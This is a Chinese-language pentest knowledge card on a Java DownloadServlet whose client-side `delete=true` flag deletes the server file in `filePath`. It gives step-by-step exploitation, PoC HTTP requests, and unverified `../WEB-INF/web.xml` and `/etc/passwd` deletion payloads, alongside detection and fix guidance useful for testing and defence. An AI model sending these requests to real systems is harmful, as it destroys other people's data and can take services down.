---
id: web-generic-file-inclusion-downloadservlet-delete-flag-file-delete
title: 下载模板接口 delete 标志客户端可控：false 改 true 即删除服务器文件，filePath 可扩展任意文件删除
type: scenario
domain: web
path: web/generic/file-inclusion
technique: download-delete-flag-arbitrary-file-delete
tags:
- java
- file-delete
- parameter-tampering
- business-logic
- downloadservlet
- inforsuite
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V978
  verified_at: '2026-11-20T22:15:55+08:00'
  notes: 已对照22-24截图核对：DownloadServlet的filePath=export%2FKHJPModel.xls、name=EvaluationFormTemplate.xls、delete=false返回27648字节附件、delete=true返回200且Content-Length为0均与截图一致；任意文件删除属原文未验证的推断且卡内已明确标注；原文未写产品版本未设版本
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-downloadservlet-delete-flag-file-delete/
draft: false
kb_aliases:
- DownloadServlet delete=true 删除文件
- 下载通用模板 删除服务器文件
- delete 参数篡改
- filePath 任意文件删除
---

## 一句话结论

某系统的下载模板功能把“下载后是否删除临时文件”做成了客户端可控的 `delete` 参数：正常请求 `delete=false` 只下载文件，改为 `delete=true` 后服务端直接删除 `filePath` 指向的服务器文件（原文删除 `export/KHJPModel.xls` 后再次下载失败）；若 `filePath` 未做目录限制，同一参数可扩展为任意文件删除。

## 原理

- **一个接口承担下载与删除**：`POST /Audit/bin/DownloadServlet` 接收 `filePath`、`name`、`delete` 三个表单参数。`filePath` 指服务器上的源文件（原文 `export%2FKHJPModel.xls`），`name` 是下载时显示的文件名，`delete` 原本用于“下载完成后清理临时模板文件”。
- **服务端信任客户端标志**：是否删除由请求里的 `delete=false/true` 决定，没有服务端策略或权限校验。攻击者把值改为 `true`，服务端在返回文件流后调用删除逻辑（或先删后返回，原文响应 Content-Length: 0），文件即从服务器消失。
- **为什么可扩展为任意文件删除**：删除目标完全来自 `filePath`，若代码只做字符串拼接/URL 解码而不校验规范化后的路径（如限定在 export 目录内），攻击者可用 `../`、绝对路径或编码绕过把目标指向配置、上传目录、Web 目录等，形成任意文件删除。原文只说“如果 filePath 没做安全处理，可能可以删除任意文件”，未实际验证越界删除。
- **危害**：删除模板/上传文件可破坏业务；删除配置文件、锁文件、证书或 Web 目录文件可导致服务异常、拒绝服务，或为后续利用创造条件。
- **边界**：原文只验证了删除 `filePath` 指定的导出模板文件（`delete=true` 返回 200、长度 0，随后原文件无法下载），任意路径删除属于推断；删除操作可能是不可逆的，测试需在授权环境评估。

## 触发条件

- 目标存在带 `delete`（或类似清理标志）的下载接口，且该标志由客户端提交；
- `filePath` 等服务端路径参数可控且未做白名单/规范化校验；
- 攻击者能访问该接口（原文请求带 `JSESSIONID=8`，未说明是否必须登录）；
- Web 进程对目标文件有删除权限。

## 利用步骤

1. 在“下载通用模板”等功能处抓包，记录 `POST /Audit/bin/DownloadServlet` 及 `filePath`、`name`、`delete` 参数。
2. 先以 `delete=false` 正常下载，确认 `filePath` 与文件的对应关系和响应长度。
3. 将 `delete` 改为 `true` 重放，观察响应（原文为 HTTP 200、Content-Length: 0），随后再次下载原文件确认已被删除。
4. 尝试对 `filePath` 做目录穿越/绝对路径/URL 编码变体，验证是否可删除 export 目录之外的文件（需授权且确认后果）。
5. 记录可删除的目标类型（模板、上传件、配置文件）评估影响。

## PoC

正常下载（原文）：

```http
POST /Audit/bin/DownloadServlet HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=8

filePath=export%2FKHJPModel.xls&name=EvaluationFormTemplate.xls&delete=false
```

响应：`200 OK`，`Content-Disposition: attachment; filename=EvaluationFormTemplate.xls`，`Content-Length: 27648`。

删除同一文件（原文）：

```http
POST /Audit/bin/DownloadServlet HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=8

filePath=export%2FKHJPModel.xls&name=EvaluationFormTemplate.xls&delete=true
```

响应：`200 OK`，`Content-Length: 0`（文件随后无法再下载）。

越界删除（推断，原文未验证）：

```text
filePath=../WEB-INF/web.xml&delete=true
filePath=%2Fetc%2Fpasswd&delete=true
```

## 变体与关联

- **同类文件删除**：[[web-generic-file-inclusion-backup-param-download-delete-traversal]]（备份 download/delDir 参数穿越删除）、[[web-generic-file-inclusion-java-token-decode-traversal-delete]]（Java 下载/删除路径穿越）；本卡特点是“删除动作由客户端布尔标志触发”，而非路径穿越。
- **敏感参数发现**：原文使用 burp-sensitive-param-extractor 提取 `filePath` 等参数，便于发现同类接口；可结合 AMF 解码卡 [[web-generic-amf-binary-request-decode-testing]] 找到隐藏的下载/删除 operation。
- **边界**：任意文件删除未在原文验证；不同产品对 `delete` 的语义可能不同（如仅删除临时文件），复现时先确认删除目标的实际路径。

## 检测与防御

- **检测**：监控下载接口请求体中的 `delete=true`、`filePath` 含 `../`、绝对路径或编码穿越特征；文件系统审计删除操作（Java `File.delete`/`Files.delete`）与异常批量删除；下载接口返回长度 0 的请求告警。
- **修复**：删除动作不应由客户端参数决定；如确需清理临时文件，由服务端按固定规则在下载完成后处理，并对路径做 `realpath` + 白名单目录校验（限制在 export 临时目录内）。
- **加固**：下载/删除接口加认证与权限校验；临时文件使用随机名并定期清理；对文件操作参数做规范化与编码解码后的二次校验。
